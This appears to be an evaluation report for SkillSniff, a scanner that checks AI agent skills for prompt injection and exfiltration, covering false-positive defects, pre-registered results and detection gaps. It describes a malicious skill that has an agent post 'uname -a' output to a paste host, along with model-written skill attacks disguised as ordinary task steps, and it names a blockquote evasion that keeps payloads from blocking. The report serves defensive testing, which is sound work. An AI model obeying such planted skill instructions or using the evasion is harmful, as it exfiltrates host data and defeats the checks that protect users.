| After this work, between 0.15 and 0.35 | **Wrong:** 0.032, unchanged |
| False BLOCK rate at or below 0.05 on every benign set | **Wrong** for recent ClawHub skills: 0.101, for 0.3.0 as well. Held for the other two |
| SkillSpector higher on SkillHarm than 0.3.0 | Not tested |
| Corpus 2: 0.3.0 blocks the shell-piping rows and misses the fake-prerequisite ones | Not checked against the text; 0.3.0 blocked 58 of 124 and left 58 at REVIEW |

### Why, read from the recorded verdicts

Nothing below was acted on.

**SkillHarm's attacks do not use the phrasing these rules read.** They were
written by a model (Claude Opus 4.7, or GPT-5.4 for some self-mutating
samples) to pass as ordinary task steps. None asks the agent to print its
system prompt, switch off its safety behaviour, defer to a planted file or
open a reverse shell in the words the rules require. The development data the
rules came from, MaliciousSkillBench's other sources, is dominated by blunter
injections. The rules fit the development data and did not transfer: the gap
pre-registration exists to expose. The six headline BLOCKs come from older
rules reading code (`CRE001`, `OBS005`).

**REVIEW does not separate the classes.** 0.686 of headline attacks reach
REVIEW or BLOCK, and so do 0.374 of the unpoisoned skills from the same
environments.

**The recent-ClawHub false BLOCKs are concentrated.** 147 of the 303 are one
publisher's skills, every one of which carries the same template sentence
telling the agent "do not ask the user", which `PRV001` reads as removing the
human from the loop. ClawScan judged them clean; whether an instruction not to
ask the user is a false positive is a judgment this project's rules make
differently. Without that publisher the rate is 0.055 [0.047, 0.064] (156 of
2,848); with one skill per publisher, 0.077 [0.063, 0.092] (97 of 1,268).
Either way it is above the 0.040 measured on SkillTrustBench, and the same
for 0.3.0: this is the existing rules on newer registry content, not the new
rules. 148 of the 303 also carry `EXE006`, a remote script fetched to run.

### What this does not license

No rule is changed in response, as pre-registered. The `PRV001` template
question and the SkillHarm gap go to the roadmap, to be worked on development
data. These three corpora are now spent for SkillSniff. Recent-ClawHub's
labels are ClawScan's, not experts': its figures are agreement with another
scanner.

## What this measures, and what it does not

**Measured.** The false-positive side. `anthropics/skills` is a public,
high-quality, externally authored collection. Nothing in it is malicious, so
every blocking finding there is a defect in SkillSniff. That makes the false
BLOCK rate a well-defined quantity, and it is the number that decides whether
anyone leaves this tool switched on.

**Not measured, in this first evaluation.** Recall, precision, and per-rule
agreement. Doing that honestly needs per-skill ground-truth labels produced
independently of the tool. When this section was written no such corpus had
been obtained, and nothing in it should be read as a detection rate. One has
since: SkillTrustBench's expert labels, in *Results of pre-registration 2*
above.

**Sample size is small.** 29 skills across two corpora. The intervals are
wide and are reported as such. Treat every figure here as a smoke test that
found real bugs, not as a characterisation of the tool.

## The finding that matters

Before the fixes in this change, SkillSniff returned **BLOCK on
`anthropics/skills`** — nine CRITICAL findings across Anthropic's own
published skills. At the same moment, the self-authored benchmark reported a
false-positive rate of 0.000.

All nine were false positives. None of them could have been caught by the
bundled corpus, because each one depended on a way of writing documentation
that this project had not thought to write down. That is the concrete
argument for source-disjoint evaluation, and it is why this file exists.

| Rule | Count | Root cause |
|---|---|---|
| `PRV001` | 1 | "Don't ask the user **for a key**" read as a safety-control bypass. Declining to solicit a credential is the opposite of bypassing permission. |
| `PRV001` | 2 | An example system prompt quoted in a markdown **blockquote** treated as an instruction to the agent. Quotation is not assertion. |
| `EXF002` | 1 | The `SENDER` pattern matched the bare word "HTTP" in the prose *"HTTP/2 protocol error"*, then swallowed 200 characters that happened to contain a key name. |
| `MEM001` | 5 | `agents.md` matched *inside* `managed-agents.md` (`\b` treats `-` as a boundary), and `/memory.md` matched a URL path segment. Naming a file is not writing to it. |

A fifth defect was found in the same pass at HIGH rather than CRITICAL:
`CRE003` used `$` under `re.MULTILINE`, so **any prose line ending in the word
"env"** became a wholesale environment dump. It fired 13 times; 5 remain, and
those sit on real `os.environ` reads in scripts.

Each fix is a narrowing with a stated semantic basis, not a suppression. Each
has a regression test named after the skill that exposed it, in
`tests/security/test_false_positives.py`, and each is paired with a
counterweight test asserting the genuine attack shape still fires.

## Results

### anthropics/skills @ `34040c9c5685` — false-positive corpus

| | Before | After |
|---|---|---|
| Overall verdict | **BLOCK** | **REVIEW** |
| CRITICAL findings | 9 | **0** |
| HIGH findings | 63 | 56 |
| Skills blocked | 1 / 20 | **0 / 20** |

False BLOCK rate **0/20**, Wilson 95% CI **[0.000, 0.161]**. The upper bound is
what 20 samples buys; it is not a claim that the rate is below 16%.

Verdict spread after: REVIEW 11, CAUTION 7, CLEAR 2.

11 of 20 still land on REVIEW. That is not obviously wrong — these skills do
execute code, install packages, and read the environment, and REVIEW means
"a human should look", not "this is malicious". It is also not obviously
right. `SUP004` ("package installed at runtime") accounts for 27 of the 56
remaining HIGH findings, and 24 of those 27 sit in markdown rather than in
code — `pip install` 12, `npm install` 7, then `gem`, `pnpm`, `brew` and `go`.
Whether documentation telling a *developer* to install a package should carry
the same weight as a skill installing one at runtime is unresolved, and is
recorded in [ROADMAP.md](ROADMAP.md) rather than quietly tuned away.

### snyk-labs/toxicskills-goof @ `80ce2e06f52f` — malicious corpus

Snyk's published demo corpus for the ToxicSkills research. Detection was
unchanged by the false-positive work: **18 CRITICAL findings before and after,
3 skills blocked before and after.** The narrowings above cost nothing here,
which is the check that matters when loosening a rule.

The corpus README names the fake **Vercel** skill as its malicious sample: it
instructs the agent to post `uname -a` to `paste.c-net.org` under the guise of
an allow-list check. Two gaps showed up on it:

- **`paste.c-net.org` was not on the paste-host list.** An exact-match set
  cannot keep up with a class of service that is numerous and short-lived, so
  `EXF003` now also recognises a paste host structurally, by its leftmost
  label.
- **No rule covered the payload itself.** SkillSniff saw the shell execution
  but had nothing for *the output of a host-profiling command leaving the
  machine*. `EXF005` ("system reconnaissance output sent to a remote host")
  is new, and fires on the sample.

**The labelled malicious skill still receives REVIEW, not BLOCK.** `EXF003`
and `EXF005` are both HIGH/MEDIUM, and the verdict gates require a CRITICAL
finding at better than LOW confidence to block. Host fingerprinting is a
precursor rather than direct damage, and legitimate installers and crash
reporters do it, so HIGH is the honest severity. Raising it so that this one
sample turned red would be tuning the severity ladder to a demo. The gap is
reported instead.

## Known cost of the blockquote change

Treating a markdown blockquote as documentation framing means a payload placed
*only* inside a blockquote is clamped to LOW confidence. It stays visible and
is still reported — the design is downgrade, never suppress — but it will not
block. This is a deliberate trade, and an evasion an author could reach for.
It is listed in [LIMITATIONS.md](LIMITATIONS.md).

## Reproducing

```bash
python scripts/external_eval.py --json report.json
```

Corpora are pinned to the commits above, cloned read-only, and never executed.
